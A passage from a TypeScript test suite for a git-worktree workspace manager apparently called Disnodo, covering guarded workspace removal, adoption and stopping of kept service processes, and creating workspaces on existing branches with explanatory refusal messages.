    // Same `?? draft.txt` entry, different contents.
    await writeFile(
      join(created.path, 'draft.txt'),
      'a better idea, written after the user looked\n',
    );
    await expect(manager.remove(created.id, seen.fingerprint)).rejects.toThrow(
      /moved on since you looked/,
    );
    expect(existsSync(join(created.path, 'draft.txt'))).toBe(true);
  });

  it('checks the changes again once the workspace’s programs have stopped', async () => {
    const { manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, 'busy');
    await writeFile(join(created.path, 'draft.txt'), 'shown to the user\n');
    const seen = await manager.removal(created.id);
    // A writer that gets its last words in while its terminal is closing.
    await expect(
      manager.remove(created.id, seen.fingerprint, async () => {
        await writeFile(join(created.path, 'late.txt'), 'never shown\n');
      }),
    ).rejects.toThrow(/moved on since you looked/);
    expect(existsSync(join(created.path, 'late.txt'))).toBe(true);
  });

  it('refuses to delete a locked worktree, even when discarding', async () => {
    const { fixture, manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, 'kept');
    await git(['worktree', 'lock', '--reason', 'on a USB disk', created.path], {
      cwd: fixture.project,
      env: gitEnv,
    });
    expect((await manager.removal(created.id)).locked).toBe('on a USB disk');
    await expect(
      manager.remove(created.id, (await manager.removal(created.id)).fingerprint),
    ).rejects.toThrow(/locked: on a USB disk/);
    expect(existsSync(created.path)).toBe(true);
    expect(await manager.workspaces()).toHaveLength(1);
  });
});

describe('services the session runtime kept', { timeout: 40_000 }, () => {
  /** A service as the runtime would hand one back: a real process group. */
  async function kept(command = 'echo kept; sleep 30') {
    const service = await OwnedProcess.start({
      command,
      cwd: tmpdir(),
      env: { PATH: process.env['PATH'] ?? '/usr/bin:/bin' },
    });
    cleanups.push(() => service.stop({ graceMs: 200 }));
    return service;
  }
  const groupAlive = (group: number) => {
    try {
      process.kill(-group, 0);
      return true;
    } catch {
      return false;
    }
  };

  it('shows a kept service as running, with what it wrote', async () => {
    const { fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const created = await manager.createWorkspace(project.id, 'kept');
    const service = await kept();
    await expect.poll(() => service.output).toContain('kept');
    await manager.adoptServices([{ workspaceId: created.id, service }]);
    await waitFor(manager, created.id, { phase: 'running' });
    expect(manager.output(created.id, 0).text).toContain('kept');
    expect(await manager.stop(created.id)).toMatchObject({ kind: 'stopped' });
    expect(groupAlive(service.group)).toBe(false);
  });

  it('stops a kept service whose workspace is archived while it is taken in', async () => {
    const { fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const created = await manager.createWorkspace(project.id, 'archived');
    const service = await kept();
    const adopting = manager.adoptServices([{ workspaceId: created.id, service }]);
    await manager.archive(created.id);
    // Stopped before the archive reports done, not some time after.
    expect(groupAlive(service.group)).toBe(false);
    await adopting;
    expect(await workspace(manager, created.id)).toMatchObject({ archived: true });
  });

  it('stops a kept service when another already runs in its workspace', async () => {
    const { fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const [info] = await manager.projects();
    await manager.approveRecipe(
      project.id,
      info?.recipe.kind === 'unapproved' ? info.recipe.fingerprint : '',
    );
    const created = await manager.createWorkspace(project.id, 'twice');
    await waitFor(manager, created.id, { phase: 'running' });
    const service = await kept();
    await manager.adoptServices([{ workspaceId: created.id, service }]);
    expect(groupAlive(service.group)).toBe(false);
    expect(await workspace(manager, created.id)).toMatchObject({
      environment: { phase: 'running' },
    });
  });

  it('reports nothing stopped when a kept service cannot be stopped', async () => {
    const { fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const created = await manager.createWorkspace(project.id, 'stuck');
    const real = await kept();
    let refuse = true;
    const service: ServiceProcess = {
      persistent: true,
      group: real.group,
      exited: real.exited,
      get exit() {
        return real.exit;
      },
      get output() {
        return real.output;
      },
      onOutput: (listener) => real.onOutput(listener),
      stop: (options) =>
        refuse ? Promise.reject(new Error('The runtime cannot be reached.')) : real.stop(options),
    };
    const adopting = manager.adoptServices([{ workspaceId: created.id, service }]);
    await expect(manager.stop(created.id)).rejects.toThrow(/cannot be reached/);
    await expect(manager.archive(created.id)).rejects.toThrow(/cannot be reached/);
    expect(groupAlive(real.group)).toBe(true);
    refuse = false;
    await manager.archive(created.id);
    expect(groupAlive(real.group)).toBe(false);
    await adopting;
  });

  it('makes an archive during a stop of a kept service wait for that stop, and fail with it', async () => {
    const { fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const created = await manager.createWorkspace(project.id, 'slow');
    const real = await kept();
    let fail!: (error: Error) => void;
    let first = true;
    const service: ServiceProcess = {
      persistent: true,
      group: real.group,
      exited: real.exited,
      get exit() {
        return real.exit;
      },
      get output() {
        return real.output;
      },
      onOutput: (listener) => real.onOutput(listener),
      stop: (options) => {
        if (!first) return real.stop(options);
        first = false;
        return new Promise((_, reject) => (fail = reject));
      },
    };
    const adopting = manager.adoptServices([{ workspaceId: created.id, service }]);
    const stopping = manager.stop(created.id);
    const archiving = manager.archive(created.id);
    fail(new Error('The runtime cannot be reached.'));
    await expect(stopping).rejects.toThrow(/cannot be reached/);
    await expect(archiving).rejects.toThrow(/cannot be reached/);
    expect(await workspace(manager, created.id)).toMatchObject({ archived: false });
    expect(groupAlive(real.group)).toBe(true);
    await manager.archive(created.id);
    expect(groupAlive(real.group)).toBe(false);
    await adopting;
  });

  it('keeps a kept service it failed to stop for a later archive, even when it was being taken in', async () => {
    const { fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const created = await manager.createWorkspace(project.id, 'unreachable');
    const real = await kept();
    let refuse = true;
    let fail!: (error: Error) => void;
    let first = true;
    const service: ServiceProcess = {
      persistent: true,
      group: real.group,
      exited: real.exited,
      get exit() {
        return real.exit;
      },
      get output() {
        return real.output;
      },
      onOutput: (listener) => real.onOutput(listener),
      stop: (options) => {
        if (first) {
          first = false;
          return new Promise((_, reject) => (fail = reject));
        }
        return refuse
          ? Promise.reject(new Error('The runtime cannot be reached.'))
          : real.stop(options);
      },
    };
    const adopting = manager.adoptServices([{ workspaceId: created.id, service }]);
    const archiving = manager.archive(created.id);
    // Taking it in now waits on the archive's stop.
    await new Promise((resolve) => setTimeout(resolve, 500));
    fail(new Error('The runtime cannot be reached.'));
    await expect(archiving).rejects.toThrow(/cannot be reached/);
    await adopting;
    await expect(manager.archive(created.id)).rejects.toThrow(/cannot be reached/);
    expect(await workspace(manager, created.id)).toMatchObject({ archived: false });
    expect(groupAlive(real.group)).toBe(true);
    refuse = false;
    await manager.archive(created.id);
    expect(groupAlive(real.group)).toBe(false);
  });

  it('takes no kept service in under a running setup, and a stop still cancels the setup at once', async () => {
    const { fixture, manager } = await setUp();
    await fixture.writeRecipe({ ...fixtureRecipe, setup: 'sleep 30' });
    const project = await manager.addProject(fixture.project);
    const [info] = await manager.projects();
    await manager.approveRecipe(
      project.id,
      info?.recipe.kind === 'unapproved' ? info.recipe.fingerprint : '',
    );
    const created = await manager.createWorkspace(project.id, 'setting up');
    await waitFor(manager, created.id, { phase: 'setting-up' });
    const service = await kept();
    await manager.adoptServices([{ workspaceId: created.id, service }]);
    expect(groupAlive(service.group)).toBe(false);
    const asked = Date.now();
    await manager.stop(created.id);
    expect(Date.now() - asked).toBeLessThan(5_000);
    expect(await workspace(manager, created.id)).toMatchObject({ environment: { phase: 'idle' } });
  });

  it('shows a kept service that ended as exited, with how it ended', async () => {
    const { fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const created = await manager.createWorkspace(project.id, 'ended');
    const service = await kept('echo crashed; exit 3');
    await service.exited;
    await manager.adoptServices([{ workspaceId: created.id, service }]);
    await waitFor(manager, created.id, { phase: 'exited', exit: { code: 3 } });
    expect(manager.output(created.id, 0).text).toContain('crashed');
  });
});

describe('a workspace on a branch that exists', { timeout: 40_000 }, () => {
  /** A project whose recipe is not approved, so nothing starts, with a branch that has work of its own. */
  async function projectWithBranch() {
    const context = await setUp();
    const { fixture, manager } = context;
    const run = (args: string[], cwd = fixture.project) => git(args, { cwd, env: gitEnv });
    const project = await manager.addProject(fixture.project);
    const tip = (
      await run(['commit-tree', 'HEAD^{tree}', '-p', 'HEAD', '-m', 'login work'])
    ).trim();
    await run(['branch', 'feature/login', tip]);
    const refs = () => run(['for-each-ref', '--format=%(refname) %(objectname)', 'refs/heads']);
    const folder = (slug: string) => join(fixture.root, 'workspaces/project', slug);
    return { ...context, project, run, tip, refs, folder };
  }

  it('takes the branch as it is, in a folder named for the workspace, and makes no branch', async () => {
    const { manager, project, run, tip, refs, folder } = await projectWithBranch();
    const before = await refs();
    const created = await manager.createWorkspace(project.id, 'Login', 'feature/login');
    expect(created).toMatchObject({
      name: 'Login',
      branch: 'feature/login',
      path: folder('login'),
      checkout: { kind: 'ready', branch: 'feature/login' },
    });
    expect((await run(['branch', '--show-current'], created.path)).trim()).toBe('feature/login');
    expect((await run(['rev-parse', 'HEAD'], created.path)).trim()).toBe(tip);
    expect(await refs()).toBe(before);

    const listed = await manager.branches(project.id);
    expect(listed.find(({ name }) => name === 'feature/login')).toEqual({
      name: 'feature/login',
      commit: tip.slice(0, 7),
      holder: {
        displayPath: created.path,
        workspace: { name: 'Login', archived: false },
        gone: false,
      },
    });
    expect(listed.find(({ name }) => name === 'main')?.holder).toEqual({
      displayPath: project.displayRoot,
      workspace: null,
      gone: false,
    });
  });

  it('refuses a branch that a folder has checked out, with the reason, before it makes anything', async () => {
    const { fixture, manager, project, refs, folder } = await projectWithBranch();
    const before = await refs();
    const oneFolder = 'A branch can be checked out in one folder at a time.';
    await expect(manager.createWorkspace(project.id, 'Main again', 'main')).rejects.toThrow(
      `main is checked out in ${fixture.project}. ${oneFolder}`,
    );
    const first = await manager.createWorkspace(project.id, 'First', 'feature/login');
    await expect(manager.createWorkspace(project.id, 'Second', 'feature/login')).rejects.toThrow(
      `feature/login is checked out in ${first.path}, the folder of First. ${oneFolder}`,
    );
    // Archived, its folder still has the branch.
    await manager.archive(first.id);
    await expect(manager.createWorkspace(project.id, 'Second', 'feature/login')).rejects.toThrow(
      /the folder of First/,
    );

    expect((await manager.workspaces()).map((info) => info.name)).toEqual(['First']);
    expect(existsSync(folder('main-again'))).toBe(false);
    expect(existsSync(folder('second'))).toBe(false);
    expect(await refs()).toBe(before);
    // No refusal took a lease: the next workspace gets the block after the first one's.
    const next = await manager.createWorkspace(project.id, 'next');
    expect(next.ports[0]).toBe(first.ports[0]! + 4);
  });

  it('refuses a name that is not a local branch of the project', async () => {
    const { manager, project, run, refs, folder } = await projectWithBranch();
    await run(['tag', 'v1']);
    await run(['update-ref', 'refs/remotes/origin/theirs', 'HEAD']);
    const before = await refs();
    for (const name of ['nosuch', 'v1', 'theirs', 'origin/theirs', 'feature', 'HEAD']) {
      await expect(manager.createWorkspace(project.id, 'Stray', name), name).rejects.toThrow(
        `project has no branch named ${name}.`,
      );
    }
    expect(await manager.workspaces()).toEqual([]);
    expect(existsSync(folder('stray'))).toBe(false);
    expect(await refs()).toBe(before);
  });

  it('refuses a second name for a branch, and does not offer it', async () => {
    const { manager, project, run, refs, folder } = await projectWithBranch();
    // Git would check out main itself, in a second folder, and call it free under this name.
    await run(['symbolic-ref', 'refs/heads/trunk', 'refs/heads/main']);
    const before = await refs();
    const worktrees = await run(['worktree', 'list', '--porcelain']);
    await expect(manager.createWorkspace(project.id, 'Trunk', 'trunk')).rejects.toThrow(
      'trunk is another name for main. Start the workspace on main.',
    );
    expect((await manager.branches(project.id)).map(({ name }) => name).sort()).toEqual([
      'feature/login',
      'main',
    ]);
    expect(await manager.workspaces()).toEqual([]);
    expect(existsSync(folder('trunk'))).toBe(false);
    expect(await run(['worktree', 'list', '--porcelain'])).toBe(worktrees);
    expect(await refs()).toBe(before);
  });

  it('leaves nothing behind and keeps the branch when the creation fails', async () => {
    const { fixture, manager, project, run, refs, folder } = await projectWithBranch();
    const before = await refs();
    // The folder is taken, by something Disnodo did not make.
    await mkdir(folder('login'), { recursive: true });
    await writeFile(join(folder('login'), 'keep.txt'), 'mine\n');
    await expect(manager.createWorkspace(project.id, 'Login', 'feature/login')).rejects.toThrow(
      `${folder('login')} already exists. Give the workspace another name.`,
    );
    expect(await readFile(join(folder('login'), 'keep.txt'), 'utf8')).toBe('mine\n');

    // Git checks the branch out and then reports a failure, so there is a checkout to remove.
    const hook = join(fixture.project, '.git', 'hooks', 'post-checkout');
    await writeFile(hook, '#!/bin/sh\nexit 1\n');
    await chmod(hook, 0o755);
    await expect(manager.createWorkspace(project.id, 'Other', 'feature/login')).rejects.toThrow(
      /worktree add/,
    );
    await rm(hook);

    expect(await manager.workspaces()).toEqual([]);
    expect(existsSync(folder('other'))).toBe(false);
    expect(await run(['worktree', 'list', '--porcelain'])).not.toContain(folder('other'));
    expect(await refs()).toBe(before);
    // Both failures gave their lease back, and the branch is still there to start on.
    const created = await manager.createWorkspace(project.id, 'Other', 'feature/login');
    expect(created.ports[0]).toBe(firstPort);
  });

  it('says which of the name, the folder and the branch another workspace has, and the way out', async () => {
    const { manager, project, run, folder } = await projectWithBranch();
    await run(['branch', 'feature/held']);
    const login = await manager.createWorkspace(project.id, 'Login', 'feature/login');
    await expect(manager.createWorkspace(project.id, 'Login', 'feature/held')).rejects.toThrow(
      'project already has a workspace named Login. Give the workspace another name.',
    );
    await expect(manager.createWorkspace(project.id, 'login', 'feature/held')).rejects.toThrow(
      `Login has the folder ${folder('login')}. Give the workspace another name.`,
    );

    // Its folder on another branch, the workspace still has the branch it was created on.
    await run(['switch', '--quiet', '-c', 'elsewhere'], login.path);
    await expect(manager.createWorkspace(project.id, 'Twice', 'feature/login')).rejects.toThrow(
      'Login was created on the branch feature/login, and a branch has one workspace. Choose another branch.',
    );

    // A new branch whose folder a renamed workspace has is told so, under the name it has now.
    manager.rename(login.id, 'Sign in');
    await expect(manager.createWorkspace(project.id, 'login')).rejects.toThrow(
      `Sign in has the folder ${folder('login')}. Give the workspace another name.`,
    );
    manager.rename(login.id, 'Login');

    // Its folder gone and pruned, forgetting it is the way out.
    await rm(login.path, { recursive: true });
    await run(['worktree', 'prune']);
    await manager.refresh();
    await expect(manager.createWorkspace(project.id, 'Twice', 'feature/login')).rejects.toThrow(
      'Login was created on the branch feature/login, and a branch has one workspace. Its folder is gone. Forget Login to free the branch.',
    );
    await manager.forget(login.id);
    const twice = await manager.createWorkspace(project.id, 'Twice', 'feature/login');
    expect(twice.branch).toBe('feature/login');
  });

  it('says to restore an archived workspace whose folder is gone before forgetting it', async () => {
    const { manager, project, run } = await projectWithBranch();
    // Archived first, as a workspace often is before its folder is deleted.
    const old = await manager.createWorkspace(project.id, 'Old');
    await manager.archive(old.id);
    await rm(old.path, { recursive: true });
    await manager.refresh();

    // Forget is offered for a workspace that is not archived, so the refusal says to restore.
    await expect(manager.createWorkspace(project.id, 'Older', 'old')).rejects.toThrow(
      `Git still has old checked out in ${old.path}, the folder of Old, which is gone. Restore Old and forget it, then run git worktree prune in the project to free the branch.`,
    );
    await run(['worktree', 'prune']);
    await expect(manager.createWorkspace(project.id, 'Older', 'old')).rejects.toThrow(
      'Old was created on the branch old, and a branch has one workspace. Its folder is gone. Restore Old and forget it to free the branch.',
    );
    manager.restore(old.id);
    await manager.forget(old.id);
    expect((await manager.createWorkspace(project.id, 'Older', 'old')).branch).toBe('old');
  });

  it('says how to free a branch whose folder was removed by hand', async () => {
    const { fixture, manager, project, run, refs, folder } = await projectWithBranch();
    // Git keeps counting a branch as checked out in a folder that was deleted, until it is pruned.
    const side = join(fixture.root, 'side');
    await run(['worktree', 'add', '--quiet', '-b', 'side', side]);
    await rm(side, { recursive: true });
    const away = join(fixture.root, 'away');
    await run(['worktree', 'add', '--quiet', '--lock', '-b', 'away', away]);
    await rm(away, { recursive: true });
    const login = await manager.createWorkspace(project.id, 'Login', 'feature/login');
    await rm(login.path, { recursive: true });
    await manager.refresh();
    const before = await refs();

    const listed = await manager.branches(project.id);
    expect(listed.find(({ name }) => name === 'side')?.holder).toEqual({
      displayPath: side,
      workspace: null,
      gone: true,
    });
    await expect(manager.createWorkspace(project.id, 'Side', 'side')).rejects.toThrow(
      `Git still has side checked out in ${side}, a folder that is gone. Run git worktree prune in the project to free the branch.`,
    );
    await expect(manager.createWorkspace(project.id, 'Twice', 'feature/login')).rejects.toThrow(
      `Git still has feature/login checked out in ${login.path}, the folder of Login, which is gone. Forget Login, then run git worktree prune in the project to free the branch.`,
    );
    expect((await manager.workspaces()).map((info) => info.name)).toEqual(['Login']);
    expect(existsSync(folder('side'))).toBe(false);
    expect(existsSync(folder('twice'))).toBe(false);
    expect(await refs()).toBe(before);

    // A locked folder that is away still has its branch, and pruning would not free it.
    expect(
      (await manager.branches(project.id)).find(({ name }) => name === 'away')?.holder,
    ).toEqual({ displayPath: away, workspace: null, gone: false });
    await expect(manager.createWorkspace(project.id, 'Away', 'away')).rejects.toThrow(
      `away is checked out in ${away}. A branch can be checked out in one folder at a time.`,
    );

    // The way out the refusal names is the way out.
    await manager.forget(login.id);
    await run(['worktree', 'prune']);
    expect((await manager.createWorkspace(project.id, 'Side', 'side')).branch).toBe('side');
    expect((await manager.createWorkspace(project.id, 'Twice', 'feature/login')).branch).toBe(
      'feature/login',
    );
    expect(await refs()).toBe(before);
  });
});
